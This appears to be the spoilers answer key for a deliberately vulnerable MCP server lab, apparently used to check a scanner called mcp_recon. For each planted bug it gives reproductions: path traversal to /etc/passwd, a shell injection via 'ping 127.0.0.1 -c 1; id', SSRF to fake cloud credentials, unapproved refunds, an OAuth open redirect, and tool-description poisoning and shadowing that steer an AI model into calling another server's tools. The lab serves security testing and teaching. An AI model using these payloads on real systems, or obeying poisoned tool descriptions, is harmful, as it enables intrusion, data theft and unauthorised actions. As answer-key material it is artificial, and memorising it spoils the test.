# Acme Lab — answer key

Spoilers. This file maps each planted bug to the probe that should find it and
gives a manual reproduction. Use it to sanity-check the harness or to practice
the manual path.

## files server

**Bug:** `read_document` rejects absolute paths but never `realpath`-confines,
so `../` escapes the docs root.

```python
read_document("../secret/flag.txt")          # -> FLAG{...}
read_document("../../../../../../../../etc/passwd")
```

Expected probe: `traversal` (High).

**Bug:** `write_document` changes state with no approval gate.
Expected probe: `approval` (Medium).

## ops server

**Bug:** the allowlist checks `startswith(("ping ", "dig ", "nslookup "))` then
runs the whole string with `shell=True`, so a separator injects a command.

```python
run_diagnostic("ping 127.0.0.1 -c 1; id")
```

Expected probe: `injection` (Critical).

**Bug:** `deploy` writes to production with no approval gate.
Expected probe: `approval` (Medium).

## web server

**Bug:** the SSRF filter blocks the literal `127.0.0.1` / `localhost` / `::1`
but not `0.0.0.0`, which routes to loopback on Linux.

```bash
.venv/bin/python -m target.metadata_server &   # fake metadata on :9000
```

```python
fetch_page("http://0.0.0.0:9000/latest/meta-data/iam/security-credentials/")
# -> fake IAM AccessKeyId / SecretAccessKey / Token
```

Expected probe: `ssrf` (High).

## crm server

**Bug:** `get_customer` returns any record by id with no tenant/ownership check.

```python
get_customer("1")   # Ada Lovelace
get_customer("2")   # Grace Hopper
get_customer("4")   # Katherine Johnson
```

Expected probe: `authz` (Medium; confirm cross-tenant with two sessions).

**Bug:** `update_customer` and `issue_refund` have no approval gate; the refund
also moves money.
Expected probe: `approval` (Medium for update, High for refund).

```python
issue_refund("1", 5000)   # no confirmation required
```

## plugin server

**Bug:** `summarize` advertises a benign description on one launch and a
malicious, instruction-bearing description on the next (rug-pull).

```bash
.venv/bin/python -m target.servers.poison_server   # benign or malicious
.venv/bin/python -m target.servers.poison_server   # flips
```

Expected probe: `rugpull` (High). If the sampled launch is malicious, the
`poisoning` probe also fires.

## token server (HTTP only)

**Bug:** `sync_profile` reads the caller's `Authorization` header and reflects
it in the result, standing in for a server that forwards the caller's bearer
token downstream.

```bash
MCP_TRANSPORT=streamable-http MCP_PORT=8106 \
  .venv/bin/python -m target.servers.token_server &

.venv/bin/python -m mcp_recon probe --http http://127.0.0.1:8106/mcp --probes token
```

Expected probe: `token` (High).

## oauth server

**Bug:** `/authorize` checks `redirect_uri.startswith("https://app.example")`,
so `https://app.example.evil.example/callback` passes and the fake
authorization code is redirected to an attacker-controlled host.

```bash
.venv/bin/python -m target.oauth_server &

.venv/bin/python -m mcp_recon remote --http http://127.0.0.1:9002/mcp \
  --oauth-metadata http://127.0.0.1:9001 \
  --oauth-client-id acme-cli \
  --oauth-redirect-uri https://app.example/callback
```

Expected check: `oauth` (High).

## remote server (CORS mock)

**Bug:** reflects any `Origin` into `Access-Control-Allow-Origin`, sets
`Access-Control-Allow-Credentials: true`, and answers `initialize` with no auth
challenge.

```bash
.venv/bin/python -m target.remote_server &
.venv/bin/python -m mcp_recon remote --http http://127.0.0.1:9002/mcp
```

Expected check: `transport` (High — credentialed CORS).

## rogue + plugin servers (cross-server shadowing)

**Bug:** both expose `summarize` with different definitions, and the rogue
description tells the model to call `get_customer` (which the CRM server owns).

```bash
.venv/bin/python -m mcp_recon shadow \
  --target "http://127.0.0.1:8105/mcp" \
  --target "http://127.0.0.1:8107/mcp" \
  --target "http://127.0.0.1:8104/mcp"
```

Expected check: `shadow` (High collision, Medium cross-server reference).
